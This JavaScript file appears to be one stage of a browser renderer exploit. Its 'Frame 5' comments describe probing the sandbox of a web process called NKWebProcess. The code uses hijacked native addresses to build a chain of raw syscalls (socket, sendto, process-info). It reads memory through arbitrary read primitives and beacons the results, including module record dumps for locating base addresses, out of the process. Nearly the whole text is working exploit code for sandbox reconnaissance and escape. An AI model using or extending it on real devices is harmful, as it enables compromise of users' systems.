function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

// Frame 5: full module record + EFAULT discrimination.
//   593(0) worked last frame (name=NKWebProcess.self) but base read 0 -
//   dump the whole 0x160 record so the real base field is visible offline.
//   sendto gave errno 14 EFAULT with a good buffer: re-run good vs a
//   known-bad buffer (0x1). Same errno for both = the sandbox lies with
//   EFAULT and the AF_INET family is closed; different errnos = the good
//   copyin was accepted and something else refused it.
function poc_run() {
  const FD = 5;

  const sa = malloc(16);
  write16(sa, 2);
  write16(sa + 2, 0x5724);
  write32(sa + 4, 0x0100007f);
  const msg = malloc(16);
  write_string(msg, "loopprobe");

  const info = malloc(0x200);
  write32(info, 0x160);

  const plan = [];
  plan.push(poc_syscall(0x61, [2, 2, 0]));
  plan.push(poc_syscall(0x85, [FD, msg, 10, 0, sa, 16]));
  plan.push(poc_call(native_context.targets.errno_fn, []));
  plan.push(poc_syscall(0x85, [FD, 1, 10, 0, sa, 16]));
  plan.push(poc_call(native_context.targets.errno_fn, []));
  plan.push(poc_syscall(0x251, [0, info]));

  setTimeout(() => {
    try {
      const slot = (k) => BigInt(stage_view.getUint32(RESULT_OFF + k * 8 + 4, true)) * 4294967296n +
        BigInt(stage_view.getUint32(RESULT_OFF + k * 8, true));
      const p1 = Number(slot(3));
      const p2 = Number(slot(5));
      beacon('ERR2', 'good=' + read32(p1) + '|bad=' + read32(p2));
      flush_beacons();

      for (let c = 0; c < 4; c++) {
        let hex = '';
        for (let o = 0; o < 0x58; o += 4) {
          hex += read32(info + c * 0x58 + o).toString(16).padStart(8, '0');
        }
        beacon('REC' + c, hex);
        flush_beacons();
      }
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
